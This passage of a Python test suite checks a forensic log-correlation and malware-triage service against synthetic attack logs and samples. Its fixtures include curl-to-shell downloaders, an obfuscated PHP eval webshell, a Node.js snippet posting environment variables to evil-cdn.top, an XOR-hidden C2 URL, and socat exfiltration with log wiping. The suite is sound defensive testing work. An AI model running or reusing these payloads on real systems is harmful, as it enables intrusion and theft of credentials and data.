                        "web_log": '198.51.100.99 - - [24/Dec/2026:02:00:00 +0000] "POST /upload.php HTTP/1.1" 200 120 "-" "curl"',
                        "auth_log": '{"UtcTime":"2026-12-24 02:05:00.000","EventID":3,"EventType":"NetworkConnect","Computer":"web-b","User":"root","ProcessId":5200,"Image":"/usr/bin/curl","DestinationIp":"203.0.113.88","DestinationPort":8443}',
                    },
                )
                assert c2.status_code == 200
                id2 = c2.json()["case_id"]

                rate_resp = client.post(
                    f"/api/cases/{id1}/enrich/ip",
                    json={"indicator": "203.0.113.88", "include_dns": False},
                )
                assert rate_resp.status_code == 200
                rate_data = rate_resp.json()
                assert rate_data["combined_score"] >= 70
                assert rate_data["beacon_suspect"] is True

                rel_resp = client.get(f"/api/cases/{id1}/relations")
                assert rel_resp.status_code == 200
                rel_data = rel_resp.json()
                assert any(
                    item["ip"] == "203.0.113.88" and any(r["case_id"] == id2 for r in item["related_cases"])
                    for item in rel_data["cross_case_ips"]
                )
                assert any("198.51.100.0/24" == sc["subnet"] for sc in rel_data["subnet_clusters"])
        finally:
            os.environ.pop("WITCHER_DB_PATH", None)
            app_module.STORE = None


def test_static_elf_xor_c2_and_inline_syscall_triage():
    """Verify Pure-Python ELF parser recovers 1-byte XOR C2 URLs and inline x86_64 syscalls safely."""
    import struct

    # Minimal valid ELF64 header (e_ident + x86_64 + shoff/shnum=0) + 0x5A XOR-encoded C2 URL + x86_64 syscall bytes
    e_ident = b"\x7fELF\x02\x01\x01" + b"\x00" * 9
    ehdr_rest = struct.pack("<HHIQQQIHHHHHH", 2, 62, 1, 0x401000, 0, 0, 0, 64, 0, 0, 64, 0, 0)
    xor_payload = bytes(b ^ 0x5A for b in b"http://45.77.12.77:8443/stage2\x00")
    inline_execve = b"\x48\xc7\xc0\x3b\x00\x00\x00\x0f\x05"  # mov rax, 59; syscall
    elf_bytes = e_ident + ehdr_rest + xor_payload + inline_execve + b"socket_connect_execve_bin_sh"

    with tempfile.TemporaryDirectory() as tmp:
        os.environ["WITCHER_DB_PATH"] = str(Path(tmp) / "elf_triage.db")
        app_module.STORE = None
        try:
            with TestClient(app) as client:
                c = client.post(
                    "/api/collect/logs",
                    json={"host": "elf-lab", "web_log": '198.51.100.10 - - [24/Dec/2026:03:00:00 +0000] "GET / HTTP/1.1" 200 10'},
                )
                cid = c.json()["case_id"]
                resp = client.post(
                    f"/api/cases/{cid}/artifacts/analyze",
                    files={"file": ("implant.bin", elf_bytes, "application/octet-stream")},
                )
                assert resp.status_code == 200
                data = resp.json()
                assert data["elf"]["arch"] == "x86_64"
                assert any("45.77.12.77:8443" in x["recovered"] for x in data["xor_recovered"])
                assert any("execve" in sc["name"] for sc in data["inline_syscalls"])
                assert "45.77.12.77:8443" in data["embedded_ips"]
                assert data["risk_score"] >= 60

                # Verify domain/DNS name enrichment returns full unified schema (never partial dict that blanks UI)
                dom_resp = client.post(
                    f"/api/cases/{cid}/enrich/ip",
                    json={"indicator": "xk92mqpz7v19.top", "include_dns": False},
                )
                assert dom_resp.status_code == 200
                dom_data = dom_resp.json()
                assert dom_data["indicator_kind"] == "domain"
                assert isinstance(dom_data["tags"], list) and len(dom_data["tags"]) >= 1
                assert "external_intel" in dom_data and "dns" in dom_data
                assert dom_data["dns"]["domain_analysis"]["dga_suspect"] is True
                assert dom_data["combined_score"] >= 60
        finally:
            os.environ.pop("WITCHER_DB_PATH", None)
            app_module.STORE = None


def test_multi_ecosystem_malware_dissection_php_js_py_go():
    """Verify static dissector covers PHP, JavaScript/Node.js, Python, and stripped Golang ELF binaries."""
    import base64
    import struct
    import zlib

    with tempfile.TemporaryDirectory() as tmp:
        os.environ["WITCHER_DB_PATH"] = str(Path(tmp) / "ecosystems.db")
        app_module.STORE = None
        try:
            with TestClient(app) as client:
                c = client.post(
                    "/api/collect/logs",
                    json={"host": "polyglot-lab", "web_log": '198.51.100.10 - - [24/Dec/2026:03:00:00 +0000] "GET / HTTP/1.1" 200 10'},
                )
                cid = c.json()["case_id"]

                # 1. PHP nested gzinflate(base64_decode) via pasted code snippet
                inner_php = b'shell_exec("curl -s http://45.77.12.78:8080/pwn.sh | sh");'
                compressed = zlib.compress(inner_php)[2:-4]
                php_code = f'<?php eval(gzinflate(base64_decode("{base64.b64encode(compressed).decode()}"))); ?>'
                r_php = client.post(
                    f"/api/cases/{cid}/artifacts/analyze",
                    data={"code_snippet": php_code, "filename": "cache.php"},
                )
                assert r_php.status_code == 200
                d_php = r_php.json()
                assert d_php["ecosystem"] == "php"
                assert any("shell_exec" in x["output"] for x in d_php["script_decoded"])
                assert "45.77.12.78:8080" in d_php["embedded_ips"]

                # 2. JavaScript / Node.js String.fromCharCode + child_process + process.env
                char_codes = ",".join(str(ord(ch)) for ch in "https://evil-cdn.top/drop")
                js_code = (
                    f'const {{ execSync }} = require("child_process"); '
                    f'const u = String.fromCharCode({char_codes}); '
                    f'execSync("curl " + u + " -d " + JSON.stringify(process.env));'
                )
                r_js = client.post(
                    f"/api/cases/{cid}/artifacts/analyze",
                    data={"code_snippet": js_code, "filename": "postinstall.js"},
                )
                assert r_js.status_code == 200
                d_js = r_js.json()
                assert d_js["ecosystem"] == "javascript"
                assert any("evil-cdn.top" in x["output"] for x in d_js["script_decoded"])
                assert any("T1059.007" == cap["mitre"] for cap in d_js["capabilities"])

                # 3. Python implant with bytes.fromhex + subprocess + socket
                py_hex = b"https://198.51.100.88:9001/exfil".hex()
                py_code = f'import subprocess, socket\ntarget = bytes.fromhex("{py_hex}").decode()\nsubprocess.Popen(["sh", "-c", target])'
                r_py = client.post(
                    f"/api/cases/{cid}/artifacts/analyze",
                    data={"code_snippet": py_code, "filename": "updater.py"},
                )
                assert r_py.status_code == 200
                d_py = r_py.json()
                assert d_py["ecosystem"] == "python"
                assert any("198.51.100.88:9001" in x["output"] for x in d_py["script_decoded"])

                # 4. Stripped Golang ELF64 with Go build ID + .gopclntab symbols
                e_ident = b"\x7fELF\x02\x01\x01" + b"\x00" * 9
                ehdr_rest = struct.pack("<HHIQQQIHHHHHH", 2, 62, 1, 0x401000, 0, 0, 0, 64, 0, 0, 64, 0, 0)
                go_blob = e_ident + ehdr_rest + b"Go build ID: abc123\x00go1.22.5\x00runtime.gopanic\x00main.startBeacon\x00os/exec.Command\x00net/http.Post\x00"
                r_go = client.post(
                    f"/api/cases/{cid}/artifacts/analyze",
                    files={"file": ("implant_go", go_blob, "application/octet-stream")},
                )
                assert r_go.status_code == 200
                d_go = r_go.json()
                assert d_go["ecosystem"] == "go-binary"
                assert d_go["go_info"]["go_version"] == "go1.22.5"
                assert "main.startBeacon" in d_go["go_info"]["symbols"]
        finally:
            os.environ.pop("WITCHER_DB_PATH", None)
            app_module.STORE = None


def test_apt_wp_cve2026_forwarder_and_sysmon_persistence():
    """Verify Sysmon EventID 11 persistence/webshell, memfd CVE-2026 root PrivEsc, socat forwarder, domain C2, and shred Covering Tracks."""
    web_log = (
        '172.16.5.10 - - [24/Dec/2026:02:05:00 +0000] "GET /blog/hello HTTP/1.1" 200 1200 "-" "Mozilla/5.0" host=wp.lab.id\n'
        '198.51.100.66 - - [24/Dec/2026:02:10:01 +0000] "GET /wp-content/plugins/elementor/readme.txt HTTP/1.1" 404 162 "-" "ffuf/v2.1" host=wp.lab.id\n'
        '198.51.100.66 - - [24/Dec/2026:02:10:02 +0000] "GET /wp-content/plugins/revslider/readme.txt HTTP/1.1" 404 162 "-" "ffuf/v2.1" host=wp.lab.id\n'
        '198.51.100.66 - - [24/Dec/2026:02:14:22 +0000] "POST /wp-content/plugins/wp-media-bridge/api/v2/import.php?action=fetch_template HTTP/1.1" 200 412 "-" "Mozilla/5.0" host=wp.lab.id xff="192.0.2.15"\n'
    )
    sysmon_log = "\n".join([
        '{"UtcTime":"2026-12-24 02:14:22.450","EventID":11,"EventType":"FileCreate","Computer":"wp.lab.id","User":"www-data","ProcessId":1412,"Image":"/usr/sbin/php-fpm8.2","TargetFilename":"/var/www/html/wp-content/uploads/2026/.cache-thumb.php"}',
        '{"UtcTime":"2026-12-24 02:14:50.110","EventID":1,"EventType":"ProcessCreate","Computer":"wp.lab.id","User":"www-data","ProcessId":6102,"Image":"/bin/dash","CommandLine":"sh -c unset HISTFILE; export HISTSIZE=0; id","ParentProcessId":1412,"ParentImage":"/usr/sbin/php-fpm8.2"}',
        '{"UtcTime":"2026-12-24 02:16:04.220","EventID":1,"EventType":"ProcessCreate","Computer":"wp.lab.id","User":"www-data","ProcessId":6188,"Image":"/memfd:k_cve2026 (deleted)","CommandLine":"[kworker/u16:2] --exploit=CVE-2026-21899 --nf-tables-uaf","ParentProcessId":6102,"ParentImage":"/bin/dash"}',
        '{"UtcTime":"2026-12-24 02:16:07.880","EventID":1,"EventType":"ProcessCreate","Computer":"wp.lab.id","User":"root","ProcessId":6201,"Image":"/usr/bin/bash","CommandLine":"/bin/bash -i","ParentProcessId":6188,"ParentImage":"/memfd:k_cve2026 (deleted)"}',
        '{"UtcTime":"2026-12-24 02:17:12.100","EventID":11,"EventType":"FileCreate","Computer":"wp.lab.id","User":"root","ProcessId":6201,"Image":"/usr/bin/bash","TargetFilename":"/etc/systemd/system/systemd-journald-sync.service"}',
        '{"UtcTime":"2026-12-24 02:17:20.400","EventID":11,"EventType":"FileCreate","Computer":"wp.lab.id","User":"root","ProcessId":6201,"Image":"/usr/bin/bash","TargetFilename":"/etc/pam.d/sshd"}',
        '{"UtcTime":"2026-12-24 02:18:10.000","EventID":1,"EventType":"ProcessCreate","Computer":"wp.lab.id","User":"root","ProcessId":6310,"Image":"/usr/bin/mysqldump","CommandLine":"mysqldump wordpress | split -b 64k - /dev/shm/.x_chunk_","ParentProcessId":6201,"ParentImage":"/usr/bin/bash"}',
        '{"UtcTime":"2026-12-24 02:18:40.000","EventID":1,"EventType":"ProcessCreate","Computer":"wp.lab.id","User":"root","ProcessId":6340,"Image":"/usr/bin/socat","CommandLine":"socat TCP-LISTEN:1443,fork,reuseaddr OPENSSL:104.21.48.12:443,verify=0","ParentProcessId":6201,"ParentImage":"/usr/bin/bash"}',
        '{"UtcTime":"2026-12-24 02:18:55.000","EventID":1,"EventType":"ProcessCreate","Computer":"wp.lab.id","User":"root","ProcessId":6355,"Image":"/usr/bin/curl","CommandLine":"curl -sk -X POST https://127.0.0.1:1443/cdn --data-binary @/dev/shm/.x_chunk_aa","ParentProcessId":6201,"ParentImage":"/usr/bin/bash"}',
        '{"UtcTime":"2026-12-24 02:18:56.200","EventID":3,"EventType":"NetworkConnect","Computer":"wp.lab.id","User":"root","ProcessId":6340,"Image":"/usr/bin/socat","DestinationIp":"104.21.48.12","DestinationPort":443,"DestinationHostname":"telemetry-edge.top"}',
        '{"UtcTime":"2026-12-24 02:19:45.000","EventID":1,"EventType":"ProcessCreate","Computer":"wp.lab.id","User":"root","ProcessId":6399,"Image":"/usr/bin/shred","CommandLine":"shred -u /dev/shm/.x_chunk_* && truncate -s 0 /var/log/auth.log","ParentProcessId":6201,"ParentImage":"/usr/bin/bash"}',
    ])
    with tempfile.TemporaryDirectory() as tmp:
        os.environ["WITCHER_DB_PATH"] = str(Path(tmp) / "apt_wp.db")
        app_module.STORE = None
        try:
            with TestClient(app) as client:
                r = client.post(
                    "/api/collect/logs",
                    json={"host": "wp.lab.id", "web_log": web_log, "auth_log": sysmon_log},
                )
                assert r.status_code == 200
                g = r.json()
                by_label = {n["label"]: n for n in g["nodes"]}
                assert ".cache-thumb.php" in by_label
                assert "systemd-journald-sync.service" in by_label
                assert by_label["systemd-journald-sync.service"]["stage"] == "Persistence"
                assert "sshd" in by_label and by_label["sshd"]["stage"] == "Persistence"
                assert "root (uid=0)" in by_label and by_label["root (uid=0)"]["is_crown_jewel"] is True
                assert "telemetry-edge.top" in by_label
                assert any("T1068" in n["ttp"]["mitre"] and "T1620" in n["ttp"]["mitre"] for n in g["nodes"])
                assert any("T1090" in n["ttp"]["mitre"] for n in g["nodes"])
                assert any("T1595.003" in n["ttp"]["mitre"] for n in g["nodes"])
                shred_node = next(n for n in g["nodes"] if "shred" in n["label"])
                assert shred_node["stage"] == "Covering Tracks"
                assert "T1070.004" in shred_node["ttp"]["mitre"]
                edge_labels = {e["label"] for e in g["edges"]}
                assert any(lbl.startswith("LOCAL_FORWARD") for lbl in edge_labels)
                assert "STAGED_CHUNK" in edge_labels
        finally:
            os.environ.pop("WITCHER_DB_PATH", None)
            app_module.STORE = None


def test_waf_bypass_vs_block_correlation():
    """Verify Cloudflare & AWS WAF JSONL ingestion distinguishes blocked scanner vs 200 OK WAF bypass."""
    cf_waf = "\n".join([
        '{"ClientIP":"198.51.100.40","ClientRequestHost":"shop.example.id","ClientRequestMethod":"GET","ClientRequestURI":"/wp-login.php","EdgeResponseStatus":403,"WAFAction":"block","WAFRuleID":"100035","EdgeStartTimestamp":"2026-12-24T03:00:01Z"}',
        '{"ClientIP":"198.51.100.40","ClientRequestHost":"shop.example.id","ClientRequestMethod":"GET","ClientRequestURI":"/.env","EdgeResponseStatus":403,"WAFAction":"block","WAFRuleID":"100036","EdgeStartTimestamp":"2026-12-24T03:00:03Z"}',
        '{"ClientIP":"203.0.113.55","ClientRequestHost":"shop.example.id","ClientRequestMethod":"GET","ClientRequestURI":"/api/products?id=1%20UNION%20SELECT%201,password%20FROM%20users","EdgeResponseStatus":200,"WAFAction":"log","WAFRuleID":"sqli-942100","EdgeStartTimestamp":"2026-12-24T03:01:10Z"}',
    ])
    aws_waf = "\n".join([
        '{"timestamp":1798081300000,"action":"BLOCK","terminatingRuleId":"AWSManagedRulesCommonRuleSet","httpRequest":{"clientIp":"198.51.100.40","uri":"/admin/config.php","httpMethod":"POST","headers":[{"name":"Host","value":"shop.example.id"}]}}',
    ])
    with tempfile.TemporaryDirectory() as tmp:
        os.environ["WITCHER_DB_PATH"] = str(Path(tmp) / "waf_test.db")
        app_module.STORE = None
        try:
            with TestClient(app) as client:
                r = client.post(
                    "/api/collect/logs-upload",
                    data={"host": "auto"},
                    files=[
                        ("files", ("cf_waf.jsonl", cf_waf.encode("utf-8"), "application/json")),
                        ("files", ("aws_waf.jsonl", aws_waf.encode("utf-8"), "application/json")),
                    ],
                )
                assert r.status_code == 200
                g = r.json()
                assert g["target_hosts"] and "shop.example.id" in g["target_hosts"][0]
                nodes_by_id = {n["id"]: n for n in g["nodes"]}
                assert "ip:203.0.113.55" in nodes_by_id
                assert any(b in nodes_by_id["ip:203.0.113.55"]["badges"] for b in ("WAF_DETECT", "WAF_BYPASS"))
                waf_detect_nodes = [
                    n for n in g["nodes"]
                    if any(b in n.get("badges", []) for b in ("WAF_DETECT", "WAF_BYPASS")) and n["node_type"] == "WebEndpoint"
                ]
                assert len(waf_detect_nodes) >= 1
                assert "T1190" in waf_detect_nodes[0]["ttp"]["mitre"]
                assert any(n["node_type"] == "WebEndpoint" and "WAF_BLOCK" in n.get("badges", []) for n in g["nodes"])
        finally:
            os.environ.pop("WITCHER_DB_PATH", None)
            app_module.STORE = None


def test_firewall_portscan_and_egress_c2():
    """Verify FortiGate KV and UFW kernel firewall logs correlate inbound port scans (T1046) and outbound C2 egress (T1041)."""
    fortigate_log = "\n".join([
        'date=2026-12-24 time=03:10:01 devname="fw-core-01" type="traffic" subtype="forward" action="deny" srcip=198.51.100.77 srcport=51200 dstip=10.10.1.15 dstport=22 proto=6 policyid=99 msg="Inbound drop"',
        'date=2026-12-24 time=03:10:02 devname="fw-core-01" type="traffic" subtype="forward" action="deny" srcip=198.51.100.77 srcport=51201 dstip=10.10.1.15 dstport=80 proto=6 policyid=99',
        'date=2026-12-24 time=03:10:03 devname="fw-core-01" type="traffic" subtype="forward" action="deny" srcip=198.51.100.77 srcport=51202 dstip=10.10.1.15 dstport=3306 proto=6 policyid=99',
        'date=2026-12-24 time=03:12:40 devname="fw-core-01" type="traffic" subtype="forward" action="accept" srcip=10.10.1.15 srcport=48912 dstip=203.0.113.200 dstport=8443 proto=6 policyid=12',
    ])
    ufw_log = (
        '2026-12-24T03:10:05Z fw-core-01 kernel: [UFW BLOCK] IN=eth0 OUT= SRC=198.51.100.77 DST=10.10.1.15 PROTO=TCP SPT=51203 DPT=443\n'
    )
    with tempfile.TemporaryDirectory() as tmp:
        os.environ["WITCHER_DB_PATH"] = str(Path(tmp) / "fw_test.db")
        app_module.STORE = None
        try:
            with TestClient(app) as client:
                r = client.post(
                    "/api/collect/logs-upload",
                    data={"host": "auto"},
                    files=[
                        ("files", ("fortigate.log", fortigate_log.encode("utf-8"), "text/plain")),
                        ("files", ("ufw.log", ufw_log.encode("utf-8"), "text/plain")),
                    ],
                )
                assert r.status_code == 200
                g = r.json()
                assert any(n["label"].startswith("FW Port Scan") and "T1046" in n["ttp"]["mitre"] for n in g["nodes"])
                outbound_nodes = [n for n in g["nodes"] if n["label"] == "203.0.113.200"]
                assert len(outbound_nodes) == 1
                assert outbound_nodes[0]["stage"] == "Post-Exploit"
                assert outbound_nodes[0]["outcome"] == "allowed_egress_unconfirmed_transfer"
                assert "T1041" not in outbound_nodes[0]["ttp"]["mitre"]
        finally:
            os.environ.pop("WITCHER_DB_PATH", None)
            app_module.STORE = None


def test_linux_auditd_wazuh_and_windows_evtx_csv():
    """Verify Linux auditd hex PROCTITLE decoding, Wazuh JSONL alerts, and Windows PowerShell 4104 EVTX CSV correlation."""
    # PROCTITLE hex for: /bin/bash -c "curl http://203.0.113.99:9000/stager.sh | sh"
    raw_cmd = b'/bin/bash\x00-c\x00curl http://203.0.113.99:9000/stager.sh | sh'
    proctitle_hex = raw_cmd.hex()
    auditd_log = "\n".join([
        'type=SYSCALL msg=audit(1798082000.123:401): arch=c000003e syscall=59 success=yes exit=0 ppid=1400 pid=4210 auid=1000 uid=0 gid=0 euid=0 comm="bash" exe="/usr/bin/bash"',
        'type=EXECVE msg=audit(1798082000.123:401): argc=3 a0="/bin/bash" a1="-c" a2="curl http://203.0.113.99:9000/stager.sh | sh"',
        f'type=PROCTITLE msg=audit(1798082000.123:401): proctitle={proctitle_hex}',
    ])
    wazuh_log = (
        '{"timestamp":"2026-12-24T03:20:05.000+0000","rule":{"level":12,"id":"100201","description":"Reverse shell or C2 payload staged via curl","mitre":{"id":["T1059.004"]}},"agent":{"name":"prod-srv-09"},"data":{"srcip":"198.51.100.88"},"full_log":"sudo bash -c curl 203.0.113.99"}\n'
    )
    evtx_csv = "\n".join([
        "UtcTime,EventID,Computer,User,ProcessId,ParentProcessId,Image,ParentImage,CommandLine",
        '"2026-12-24T03:21:00Z",4104,"prod-srv-09","CORP\\\\admin",7820,4100,"C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe","cmd.exe","powershell.exe -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"',
    ])
    with tempfile.TemporaryDirectory() as tmp:
        os.environ["WITCHER_DB_PATH"] = str(Path(tmp) / "endpoint_adapters.db")
        app_module.STORE = None
        try:
            with TestClient(app) as client:
                r = client.post(
                    "/api/collect/logs-upload",
                    data={"host": "auto"},
                    files=[
                        ("files", ("audit.log", auditd_log.encode("utf-8"), "text/plain")),
                        ("files", ("wazuh_alerts.jsonl", wazuh_log.encode("utf-8"), "application/json")),
                        ("files", ("ps_events.csv", evtx_csv.encode("utf-8"), "text/csv")),
                    ],
                )
                assert r.status_code == 200
                g = r.json()
                labels = " | ".join(n["label"] for n in g["nodes"])
                assert "bash" in labels.lower()
                assert "powershell.exe" in labels.lower()
                assert any("T1059.001" in n["ttp"]["mitre"] for n in g["nodes"])
                assert any("203.0.113.99" in n["label"] or "203.0.113.99" in str(n.get("ai_rationale", "")) or any("203.0.113.99" in ev.get("snippet", "") for ev in n.get("evidence", [])) for n in g["nodes"])
        finally:
            os.environ.pop("WITCHER_DB_PATH", None)
            app_module.STORE = None


def test_flexible_fields_and_headerless_edr_waf_fw():
    """Verify # Fields: and headerless columnar EDR/WAF/FW logs with UTC+7 timezone offsets correlate dynamically."""
    edr_fields = "\n".join([
        "# Fields: timestamp host event_type user pid ppid process command_line details",
        "2026-12-24T09:00:10+07:00 edge-01 PROCESS www-data 2210 1102 php-fpm php-fpm: pool www normal",
        "2026-12-24T09:03:16+07:00 edge-01 PROCESS www-data 3301 2210 sh sh -c id spawned_by_web",
        "2026-12-24T09:03:18+07:00 edge-01 PROCESS www-data 3303 3301 curl curl -fsS http://198.51.100.77:8080/audit-check -o /tmp/.audit-check download",
        "2026-12-24T09:03:23+07:00 edge-01 FILE www-data 3304 3301 file_create path=/tmp/.audit-check size=18432",
        "2026-12-24T09:03:29+07:00 edge-01 PROCESS www-data 3306 3301 .audit-check /tmp/.audit-check --version exec_tmp",
    ])
    waf_headerless = "\n".join([
        "2026-12-24T09:03:12+07:00 edge-01 198.51.100.77 POST /tools/convert 403 BLOCK 932100 command_operator",
        "2026-12-24T09:03:16+07:00 edge-01 198.51.100.77 POST /tools/convert 200 DETECT 932100 command_injection_pattern",
    ])
    fw_fields = "\n".join([
        "# Fields: timestamp host device action src_ip:src_port dst_ip:dst_port proto rule",
        "2026-12-24T09:03:19+07:00 edge-01 fw ALLOW 10.10.20.15:43122 198.51.100.77:8080 TCP WEB_EGRESS",
        "2026-12-24T09:04:02+07:00 edge-01 fw DENY 10.10.20.15:43130 192.0.2.90:4444 TCP EGRESS_RESTRICT",
    ])
    with tempfile.TemporaryDirectory() as tmp:
        os.environ["WITCHER_DB_PATH"] = str(Path(tmp) / "flex_cols.db")
        app_module.STORE = None
        try:
            with TestClient(app) as client:
                r = client.post(
                    "/api/collect/logs-upload",
                    data={"host": "auto"},
                    files=[
                        ("files", ("edr.log", edr_fields.encode("utf-8"), "text/plain")),
                        ("files", ("waf.log", waf_headerless.encode("utf-8"), "text/plain")),
                        ("files", ("firewall.log", fw_fields.encode("utf-8"), "text/plain")),
                    ],
                )
                assert r.status_code == 200
                g = r.json()
                assert g["target_hosts"] == ["edge-01"]
                labels = {n["label"]: n for n in g["nodes"]}
                assert "198.51.100.77" in labels
                assert "WAF DETECT (932100)" in labels
                assert ".audit-check" in labels
                assert "curl (pid 3303)" in labels
                assert "192.0.2.90" in labels
                assert any(e["source"].endswith("3303") and e["target"].endswith(".audit-check") and e["label"] == "DOWNLOADED_TO" for e in g["edges"])
                assert any(e["source"].endswith(".audit-check") and e["target"].endswith("3306") and e["label"] == "EXECUTED_PAYLOAD" for e in g["edges"])
                assert not any(e["target"].endswith("3305") and e["label"] == "EXECUTED_PAYLOAD" for e in g["edges"])
        finally:
            os.environ.pop("WITCHER_DB_PATH", None)
            app_module.STORE = None


def test_audit_hardening_dfir_level1_negative_controls_and_grc():
    """Verify full remediation against DFIR_Level_1_Easy patterns: no fake exfil/scan/SQLi/persistence/compliance."""
    edr_log = "\n".join([
        "# Fields: timestamp host event_type user pid ppid process command_line details",
        "2026-12-23T09:02:10+07:00 web-01 PROCESS root 120 1 /usr/sbin/cron /usr/sbin/cron -f daemon",
        "2026-12-23T09:03:17+07:00 web-01 PROCESS www-data 3301 2210 /bin/sh sh -c id uid=33(www-data)",
        "2026-12-23T09:03:17+07:00 web-01 PROCESS www-data 3302 3301 /usr/bin/id id uid=33(www-data) gid=33(www-data) groups=33(www-data)",
        "2026-12-23T09:03:20+07:00 web-01 PROCESS www-data 3303 2210 /usr/bin/curl curl -fsS http://198.51.100.77:8080/audit-check -o /tmp/.audit-check payload_dl",
        "2026-12-23T09:03:20+07:00 web-01 FILE www-data 3304 3301 /tmp/.audit-check file_create path=/tmp/.audit-check sha256=deadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbee",
        "2026-12-23T09:03:21+07:00 web-01 PROCESS www-data 3305 3301 /bin/chmod chmod +x /tmp/.audit-check perm_change",
        "2026-12-23T09:03:22+07:00 web-01 NETWORK www-data 3303 2210 /usr/bin/curl outbound_connection dst=198.51.100.77:8080 result=success",
    ])
    waf_log = "\n".join([
        "# Fields: timestamp host client_ip method uri status action rule_id details",
        "2026-12-23T09:03:12+07:00 web-01 198.51.100.77 POST /tools/convert 403 BLOCK 932100 RCE command injection attempt",
        "2026-12-23T09:03:16+07:00 web-01 198.51.100.77 POST /tools/convert 200 DETECT 932100 RCE command injection attempt",
    ])
    fw_log = "\n".join([
        "# Fields: timestamp action proto src_ip:src_port dst_ip:dst_port host rule details",
        "2026-12-23T09:01:05+07:00 DENY TCP 198.51.100.77:50401 10.10.20.15:22 web-01 ssh_deny blocked",
        "2026-12-23T09:03:20+07:00 ALLOW TCP 10.10.20.15:43122 198.51.100.77:8080 web-01 egress_http allowed",
        "2026-12-23T09:03:30+07:00 DENY TCP 10.10.20.15:43130 192.0.2.90:4444 web-01 c2_block denied",
    ])
    with tempfile.TemporaryDirectory() as tmp:
        os.environ["WITCHER_DB_PATH"] = str(Path(tmp) / "audit_level1.db")
        app_module.STORE = None
        try:
            with TestClient(app) as client:
                r = client.post(
                    "/api/collect/logs-upload",
                    data={"host": "auto"},
                    files=[
                        ("files", ("edr.log", edr_log.encode("utf-8"), "text/plain")),
                        ("files", ("waf.log", waf_log.encode("utf-8"), "text/plain")),
                        ("files", ("firewall.log", fw_log.encode("utf-8"), "text/plain")),
                    ],
                )
                assert r.status_code == 200
                g = r.json()
                assert g["bytes_dropped_on_target"] is None
                nodes_by_id = {n["id"]: n for n in g["nodes"]}
                signal_nodes = [n for n in g["nodes"] if not n["is_noise"]]

                # 1. No confirmed Exfiltration or Persistence when only download + blocked egress + /tmp file exist
                assert not any(n["stage"] == "Exfiltration" for n in signal_nodes)
                assert not any(n["stage"] == "Persistence" for n in signal_nodes)

                # 2. Blocked egress 192.0.2.90 marked outcome=blocked and excludes T1041
                blk = nodes_by_id["fwblkegress:web-01:192.0.2.90"]
                assert blk["outcome"] == "blocked"
                assert "T1041" not in blk["ttp"]["mitre"]

                # 3. Single denied :22 packet is NOT a port scan / T1046
                assert not any("Port Scan" in n["label"] or "T1046" in n["ttp"]["mitre"] for n in signal_nodes)

                # 4. curl -o and 198.51.100.77:8080 map to T1105 download, not T1041
                assert "ingress_dl:web-01:198.51.100.77" in nodes_by_id
                assert "T1105" in nodes_by_id["ingress_dl:web-01:198.51.100.77"]["ttp"]["mitre"]

                # 5. Unobserved PPID 2210 groups siblings 3301 & 3303 cleanly; chmod is MODIFIED_PERMS, not EXECUTED_PAYLOAD
                assert "ctx:web-01:ppid:2210" in nodes_by_id
                assert nodes_by_id["ctx:web-01:ppid:2210"]["is_context_ancestor"] is True
                assert any(e["source"] == "ctx:web-01:ppid:2210" and e["target"].endswith("3301") for e in g["edges"])
                assert any(e["source"] == "ctx:web-01:ppid:2210" and e["target"].endswith("3303") for e in g["edges"])
                assert any(e["source"].endswith(".audit-check") and e["target"].endswith("3305") and e["label"] == "MODIFIED_PERMS" for e in g["edges"])

                # 6. Command line preserving spaces despite details column, plus 63-char SHA-256 warning & populated EvidenceRef.sha256
                assert "groups=33(www-data)" in nodes_by_id["sysmon:web-01:pid:3302"]["evidence"][0]["raw_line"]
                assert "INVALID_HASH_LEN" in nodes_by_id["sysfile:web-01:.audit-check"]["badges"]
                for n in signal_nodes:
                    for ev in n["evidence"]:
                        assert len(ev["sha256"]) == 64

                # 7. WAF CRS 932100 identified as OS Command Injection (not SQLi)
                waf_nd = next(n for n in signal_nodes if n["label"].startswith("WAF DETECT"))
                assert "OS Command Injection" in waf_nd["subtitle"]
                assert "SQL" not in waf_nd["ai_rationale"]

                # 8. GRC distinguishes Pending Verification, Not Assessed, Not Applicable, and stream-vs-inline SHA-256
                comp = client.get(f"/api/cases/{g['case_id']}/compliance").json()
                ctrls = {c["control_id"]: c for c in comp["controls"]}
                assert ctrls["BI PADG-24"]["status"] == "Not Applicable"
                assert ctrls["NIST AC-6"]["status"] == "Not Assessed"
                assert ctrls["PCI-DSS 10.3"]["status"] == "Not Assessed"
                assert ctrls["NIST SI-4"]["status"] == "Pending Verification"
                assert ctrls["PCI-DSS 7.2"]["status"] == "Pending Verification"
                assert ctrls["OJK POJK-11"]["status"] == "Comply"
                assert "non-64-hex" in ctrls["OJK POJK-11"]["detail"]

                # 9. Report generation respects TLP:CLEAR, Unsigned Draft, and no SQLi/chunked-base64 hallucinations
                rep = client.post(f"/api/cases/{g['case_id']}/report", json={"sections": ["executive", "methodology", "findings", "iocs", "compliance", "custody"]})
                assert rep.status_code == 200
                md = rep.json()["markdown"]
                assert "TLP:CLEAR" in md
                assert "Unsigned Draft" in md
                assert "SQLi INTO OUTFILE" not in md
                assert "0B` dropped" not in md
        finally:
            os.environ.pop("WITCHER_DB_PATH", None)
            app_module.STORE = None
